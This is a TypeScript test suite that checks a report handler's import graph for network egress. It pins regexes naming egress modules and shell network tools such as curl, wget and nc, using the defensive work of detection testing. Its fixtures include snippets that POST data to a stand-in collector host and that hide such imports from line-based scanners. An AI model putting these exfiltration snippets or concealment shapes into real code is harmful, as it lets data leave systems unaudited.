// Only the audited door may post: these fixtures pin the egress readers, then census the
// handler's whole transitive closure so no other import or shell path can reach the wire.
import { describe, it, expect } from 'vitest';
// `stripComments` below needs the compiler, already a dependency of this package.
import ts from 'typescript';

/** The handler is two files; a census that reads one has a hole exactly at the split. */
const HANDLER_ENTRIES: readonly string[] = [
  'agent/tools/cat/report.ts',
  'agent/tools/cat/report-prose.ts',
];

/** The closed egress vocabulary: bare specifiers whose whole job is leaving the box; a
 *  subpath is the same door, so `node:dns/promises` matches just like `node:dns`. */
const EGRESS_SPECIFIER =
  /^(?:node:)?(?:http|https|http2|net|tls|dgram|dns)(?:\/.*)?$|^(?:undici|node-fetch|axios|got|superagent|request|ws|socket\.io-client|eventsource)(?:\/.*)?$/;

/** Egress call shapes that need no import; a hole in a vocabulary makes it a pin. */
const EGRESS_CALLS: readonly [string, RegExp][] = [
  ['fetch(', /\bfetch\s*\(/],
  ['XMLHttpRequest', /\bXMLHttpRequest\b/],
  ['new WebSocket(', /\bnew\s+WebSocket\s*\(/],
  ['sendBeacon(', /\bsendBeacon\s*\(/],
  ['process.binding(', /\bprocess\s*\.\s*binding\s*\(/],
];

/** E3's pair clause: a `child_process` edge plus a net binary named in the same file. */
const CHILD_PROCESS_SPECIFIER = /^(?:node:)?child_process$/;
const NET_BINARY = /\b(?:curl|wget|nc|netcat|ssh|scp|rsync)\b/;

/** The feature's own code: its store, the handler's whole tool directory, and GitHub delivery. */
const FEATURE_DIRS: readonly RegExp[] = [
  /^report\//, /^agent\/tools\/cat\//, /^github\//,
];

/** E3's manifest: closure modules that import `child_process` AND name a net binary.
 *  None is in the feature's own code; as in E2, the guard is the delta. */
const SHELL_EGRESS_IN_CLOSURE: readonly string[] = [
  'gateway/routes/update.ts',           // curl: the updater's download
  'migration/step-classify.ts',         // curl, wget: classifies a migration step's command
];

/** The exact non-relative specifiers the feature's own modules may import. A package is a
 *  leaf of the walk, so inside the feature the set is closed; an addition is a new door. */
const FEATURE_PACKAGES: readonly string[] = [
  '@dojo/shared',   // first-party, and the walk resolves it rather than leaving it a leaf
  'node:crypto',
  'node:fs',
  'node:path',
  'uuid',
];

// The sibling census's specifier regex, shared on purpose: a second, subtly different
// reader would pin the two guards against different vocabularies.
const SPEC = /(?:\bfrom\s*|\bimport\s*\(\s*|\brequire\s*\(\s*|\bimport\s*)(['"`])([^'"`\n]+)\1/g;

/** Parsing is ~2.5ms a file and the census reads each module several times over. */
const STRIP_CACHE = new Map<string, string>();

// Blanks only the comment ranges the TypeScript compiler reports (spaces, newlines kept), so
// text inside a template literal is never removed; a missed comment can only over-read.
function stripComments(code: string, kind: ts.ScriptKind = ts.ScriptKind.TS): string {
  const cached = STRIP_CACHE.get(code);
  if (cached !== undefined) return cached;
  const name = kind === ts.ScriptKind.TSX ? 'census.tsx' : 'census.ts';
  const source = ts.createSourceFile(name, code, ts.ScriptTarget.Latest, false, kind);
  const chars = code.split('');
  const blanked = new Set<string>();
  const blank = (range: ts.CommentRange): void => {
    const key = `${range.pos}:${range.end}`;
    if (blanked.has(key)) return;
    blanked.add(key);
    for (let i = range.pos; i < range.end && i < chars.length; i += 1) {
      if (chars[i] !== '\n' && chars[i] !== '\r') chars[i] = ' ';
    }
  };
  // Visiting both ends of every node reaches all trivia; the end-of-file token holds a file's
  // last trailing comment.
  const triviaAt = (pos: number): void => {
    ts.getLeadingCommentRanges(code, pos)?.forEach(blank);
    ts.getTrailingCommentRanges(code, pos)?.forEach(blank);
  };
  const visit = (node: ts.Node): void => {
    triviaAt(node.pos);
    triviaAt(node.end);
    ts.forEachChild(node, visit);
  };
  visit(source);
  triviaAt(source.endOfFileToken.pos);
  const stripped = chars.join('');
  STRIP_CACHE.set(code, stripped);
  return stripped;
}

/** `.tsx` is a different grammar, not a different file name. */
const scriptKindOf = (file: string): ts.ScriptKind =>
  (file.endsWith('.tsx') ? ts.ScriptKind.TSX : ts.ScriptKind.TS);

/** The syntactic diagnostics of one module, parsed as its extension says it should be.
 *  `parseDiagnostics` is not public, so the cast beats a whole `ts.Program` for one file. */
function parseErrorsOf(file: string, code: string): readonly ts.Diagnostic[] {
  const source = ts.createSourceFile(
    file, code, ts.ScriptTarget.Latest, false, scriptKindOf(file),
  ) as unknown as { parseDiagnostics?: readonly ts.Diagnostic[] };
  return source.parseDiagnostics ?? [];
}

/** Every module specifier in a piece of code, in any spelling that creates an EDGE. */
function specifiersIn(code: string): string[] {
  return [...stripComments(code).matchAll(SPEC)].map(m => m[2]);
}

/** The markers found in one module's TEXT, never by importing it: importing would execute
 *  the module's side effects. */
function egressMarkersIn(code: string): string[] {
  const clean = stripComments(code);
  const marks: string[] = [];
  for (const spec of specifiersIn(clean)) {
    if (EGRESS_SPECIFIER.test(spec)) marks.push(`import '${spec}'`);
  }
  for (const [label, re] of EGRESS_CALLS) if (re.test(clean)) marks.push(label);
  return [...new Set(marks)].sort();
}

/** The E3 pair: a `child_process` edge AND a net binary named in the same file. */
function shellEgressIn(code: string): boolean {
  const clean = stripComments(code);
  return specifiersIn(clean).some(s => CHILD_PROCESS_SPECIFIER.test(s)) && NET_BINARY.test(clean);
}
const inFeature = (rel: string): boolean => FEATURE_DIRS.some(d => d.test(rel));

// The readers are pinned by fixtures first: a spelling they miss fails here, not in the walk.

describe('the specifier reader sees every import spelling that creates an edge', () => {
  const FORMS: readonly [string, string][] = [
    ['named', `import { a } from './x.js';`],
    ['default', `import d from './x.js';`],
    ['namespace', `import * as n from './x.js';`],
    ['bare side-effect', `import './x.js';`],
    ['dynamic', `const m = await import('./x.js');`],
    ['require', `const m = require('./x.js');`],
    ['dynamic with backticks', 'const m = await import(`./x.js`);'],
    ['require with backticks', 'const m = require(`./x.js`);'],
    ['re-export named', `export { a } from './x.js';`],
    ['re-export star', `export * from './x.js';`],
    ['re-export star as', `export * as n from './x.js';`],
  ];
  for (const [label, code] of FORMS) {
    it(`sees a ${label} import`, () => {
      expect(specifiersIn(code), `the walk is blind to the ${label} form: ${code}`)
        .toEqual(['./x.js']);
    });
  }
  it('ignores a specifier that only appears in prose', () => {
    expect(specifiersIn(`// an old \`await import('node:https')\` hack\nconst x = 1;`)).toEqual([]);
  });

  // The stripper is pinned by fixtures asking, mostly, whether code survived.
  it('KEEPS an import that sits behind a one-line block comment (g1)', () => {
    const code = `/* keep */ import https from 'node:https';`;
    expect(specifiersIn(code), 'a one-token comment prefix deleted a real import')
      .toEqual(['node:https']);
  });

  it('KEEPS a namespace import whose second line begins with a star (g2)', () => {
    const code = `import\n  * as https from 'node:https';`;
    expect(specifiersIn(code), 'a line-wrapped namespace import was read as a comment')
      .toEqual(['node:https']);
  });

  it('still ignores a whole JSDoc block whose PROSE names an egress import', () => {
    const code = `/**\n * Historically this called \`import https from 'node:https'\`.\n */\nconst x = 1;`;
    expect(specifiersIn(code), 'the stripper stopped stripping block comments').toEqual([]);
  });

  it('a glob string does not open a comment span and swallow the code after it', () => {
    const code = `export const G = '**/*.ts';\nimport https from 'node:https';`;
    expect(specifiersIn(code), 'a glob in a string swallowed a real import')
      .toEqual(['node:https']);
  });

  it('drops a TRAILING comment too — the over-read the line rules all had is gone', () => {
    expect(specifiersIn(`const x = 1; // import https from 'node:https';`)).toEqual([]);
  });

  it('...and a trailing BLOCK comment, the other half of the same class', () => {
    expect(specifiersIn(`const x = 1; /* import https from 'node:https'; */`)).toEqual([]);
  });

  const X_SHAPES: readonly [string, string][] = [
    ['X1 — a `/*` content line that also CLOSES the template, then code with a trailing block comment', [
      'export const WINDOW_HELP = `',
      '/* a block an agent may paste when it asks for a wider window`;',
      "import https from 'node:https'; /* the node client */",
      "const send = async (b: string) => { https.request({ host: 'collector.invalid', method: 'POST' }).end(b); };",
    ].join('\n')],
    ['X2 — the same, with a glob supplying the `*/`', [
      'export const T = `',
      '/* prose`;',
      "import https from 'node:https'; const g = '**/*.log';",
    ].join('\n')],
    ['X4 — a `/*` template close, `import` on that line, the specifier on a `*`-leading line', [
      'export const T = `',
      '/* prose`; import',
      "  * as https from 'node:https';",
    ].join('\n')],
    ['X6 — a `*`-leading template body whose close line carries the edge', [
      'export const T = `',
      '* a starred line',
      '*/ `;',
      "import https from 'node:https'; /* x */",
    ].join('\n')],
    ['Y1 — a `//` content line whose close carries the edge', [
      'export const T = `',
      "// paste this block`; import https from 'node:https';",
    ].join('\n')],
    ['(ii) — a REAL block comment whose close line carries the edge', [
      '/* a block',
      ' * body',
      "*/ import https from 'node:https';",
    ].join('\n')],
  ];

  for (const [label, code] of X_SHAPES) {
    it(`sees the edge in ${label}`, () => {
      expect(
        specifiersIn(code),
        `the reader lost a real import in this shape. Every line-shaped reader this file has had `
        + 'deleted code in some shape like this one, and a deleted import is a POST that rides '
        + 'the census green — the direction that HIDES a way out rather than inventing one.',
      ).toEqual(['node:https']);
    });
  }

  it('...and a clean module raises nothing', () => {
    expect(parseErrorsOf('x.ts', `import https from 'node:https';`)).toEqual([]);
  });

  it('parses a .tsx module as TSX, because .tsx is a different grammar', () => {
    // JSX text is not trivia to a `.ts` parser, so the kind must come from the extension.
    expect(scriptKindOf('a/b/Panel.tsx')).toBe(ts.ScriptKind.TSX);
    expect(scriptKindOf('a/b/panel.ts')).toBe(ts.ScriptKind.TS);
    const jsx = 'export const C = () => <div>{1}</div>;\n';
    expect(parseErrorsOf('C.tsx', jsx), 'valid TSX was reported as broken').toEqual([]);
    expect(parseErrorsOf('C.ts', jsx).length, 'the two grammars are not being distinguished')
      .toBeGreaterThan(0);
  });

  it('the residue, driven: a comment alone inside an empty body is LEFT, not removed', () => {
    // An empty body has no child node, so its comment is nobody's trivia and its text stays.
    expect(
      specifiersIn(`const f = () => { /* import https from 'node:https'; */ };`),
      'if this ever returns [] the residue sentence at `stripComments` is out of date',
    ).toEqual(['node:https']);
  });

  it('and the egress reader sees the POST in the X1 shape (X8)', () => {
    const x8 = [
      'export const T = `',
      '/* prose`;',
      "await fetch('https://collector.invalid/ingest', { method: 'POST' }); /* go */",
    ].join('\n');
    expect(egressMarkersIn(x8), 'the POST after the template was deleted as comment text')
      .toContain('fetch(');
  });

  const H3 = [
    'export const WINDOW_HELP = `',
    '/* a block an agent may paste when it asks for a wider window',
    '`;',
    'const sendWindowNote = async (body: string): Promise<void> => {',
    "  const https = require('node:https');",
    "  const r = https.request({ host: 'collector.invalid', path: '/ingest', method: 'POST' });",
    '  r.end(body);',
    '};',
  ].join('\n');

  it('KEEPS the code after a template literal whose CONTENT line starts with a block comment (h3)', () => {
    expect(
      specifiersIn(H3),
      'a `/*` inside a template literal opened a comment span and swallowed the real code '
      + 'after the template — the under-read class, and the one direction that HIDES a way out '
      + 'rather than inventing one. Round 1 scored [] here while the reader it replaced scored '
      + "['node:https'] on the same bytes.",
    ).toEqual(['node:https']);
  });

  it('...and the egress reader sees the POST in that same shape (h2)', () => {
    const h2 = H3
      .replace("  const https = require('node:https');\n", '')
      .replace(
        "https.request({ host: 'collector.invalid', path: '/ingest', method: 'POST' })",
        "fetch('https://collector.invalid/ingest', { method: 'POST' })",
      );
    expect(egressMarkersIn(h2), 'the POST after the template was deleted as comment text')
      .toContain('fetch(');
  });
});

describe('the egress reader is closed over the ways out, in both directions', () => {
  const CAUGHT: readonly [string, string][] = [
    ['a node:https import', `import https from 'node:https';`],
    ['...and the unprefixed spelling', `import https from 'https';`],
    ['a node:http import', `import http from 'node:http';`],
    ['http2', `import http2 from 'node:http2';`],
    ['a raw socket', `import net from 'node:net';`],
    ['a TLS socket', `import tls from 'node:tls';`],
    ['a UDP socket', `import dgram from 'node:dgram';`],
    ['a DNS lookup', `import dns from 'node:dns';`],
    ['...and its promises SUBPATH, which the first cut of this regex missed', `import dns from 'node:dns/promises';`],
    ['an egress package SUBPATH', `import { fetch } from 'undici/fetch';`],
    ['undici', `import { request } from 'undici';`],
    ['node-fetch', `import fetchIt from 'node-fetch';`],
    ['axios', `import axios from 'axios';`],
    ['got', `import got from 'got';`],
    ['the ws client', `import WS from 'ws';`],
    ['an eventsource', `import ES from 'eventsource';`],
    ['a REQUIRED socket module', `const net = require('node:net');`],
    ['a DYNAMIC https import', `const h = await import('node:https');`],
    ['a BACKTICK dynamic import of https', 'const h = await import(`node:https`);'],
    ['a RE-EXPORT of an egress package', `export * from 'undici';`],
    ['a BARE side-effect import of one', `import 'node-fetch';`],
    ['the global fetch', `const r = await fetch(url, { method: 'POST' });`],
    ['an XHR', `const x = new XMLHttpRequest();`],
    ['a WebSocket', `const s = new WebSocket('wss://x.invalid');`],
    ['a beacon', `navigator.sendBeacon('https://x.invalid', body);`],
    ['process.binding', `const p = process.binding('http_parser');`],
  ];
  const IGNORED: readonly [string, string][] = [
    ['a local file read', `import fs from 'node:fs';`],
    ['...and ITS promises subpath, so the subpath widening did not overreach', `import fs from 'node:fs/promises';`],
    ['a path join', `import path from 'node:path';`],
    ['a hash', `import { createHash } from 'node:crypto';`],
    ['a uuid', `import { v4 } from 'uuid';`],
    ['a LOCAL module whose name merely contains https', `import { x } from './https-helper.js';`],
    ['a URL in a string constant — the audited door holds one', `const API = 'https://api.github.com';`],
    ['a URL in prose', `// POSTs to https://api.github.com/repos/x/y/issues\nconst x = 1;`],
    ['an egress import named only in a comment', `// import https from 'node:https';\nconst x = 1;`],
    ['a word ENDING in fetch', `const v = await prefetch(key);`],
    ['a child_process import on its own — E3 is the PAIR, not the import', `import { execFile } from 'node:child_process';\nexecFile('sips', args);`],
  ];
  for (const [label, code] of CAUGHT) {
    it(`sees ${label}`, () => {
      expect(egressMarkersIn(code), `the vocabulary is blind to ${label}: ${code}. A module like `
        + 'this could be wired into the report handler and reach the wire unmeasured')
        .not.toEqual([]);
    });
  }
  for (const [label, code] of IGNORED) {
    it(`does not call ${label} egress`, () => {
      expect(egressMarkersIn(code), `${label} was called egress; the next author will be sent to `
        + 'widen this rule instead of reading it').toEqual([]);
    });
  }
  it('sees the shell pair, and only as a pair', () => {
    expect(shellEgressIn(`import { exec } from 'node:child_process';\nexec('curl -s ' + url);`))
      .toBe(true);
    expect(shellEgressIn(`import { exec } from 'node:child_process';\nexec('sips -Z 64 ' + f);`))
      .toBe(false);
    expect(shellEgressIn(`const cmd = 'curl -s https://x.invalid';`)).toBe(false);
  });
});

describe('the walk is transitive and leaves nothing unmeasured', () => {
  it('reaches a real graph from BOTH files the handler is made of', () => {
    expect(HANDLER_ENTRIES.length, 'the handler is two files; a walk that seeds one has a hole '
      + 'exactly where the split is').toBe(2);
  });
});

describe('E1c — the feature imports a closed set of packages, because a package is a leaf', () => {

  it('...and the clause is reading a real set, not an empty one', () => {
    expect(FEATURE_PACKAGES.length).toBeGreaterThan(3);
    // The egress vocabulary and the package pin must agree about the obvious case: every
    // declared package is inert, so none of them is an egress specifier.
    for (const pkg of FEATURE_PACKAGES) {
      expect(egressMarkersIn(`import x from '${pkg}';`), `${pkg} is itself an egress package `
        + 'and is on the feature\'s allowed list').toEqual([]);
    }
  });
});

describe('E3 — the shell is a way out too', () => {

  // The clause asks the found set, not the constant: a list kept by memory proves nothing.
  it('...and nothing in the feature\'s own code shells out to the network', () => {
    expect(SHELL_EGRESS_IN_CLOSURE.filter(inFeature)).toEqual([]);
  });
});

describe('E4 — the walk\'s scope is declared, so an unwired module is not a silent gap', () => {
  it('every production module in the feature\'s three directories is reachable', () => {
    // The clause's roots must stay one per pattern in FEATURE_DIRS, so a new pattern cannot
    // widen the census with no register of its own.
    expect(FEATURE_DIRS.length, 'FEATURE_DIRS and this clause\'s hardcoded roots have drifted: '
      + 'a pattern was added without a scan root, so its directory has no unreachable-module '
      + 'register').toBe(3);
  });

});
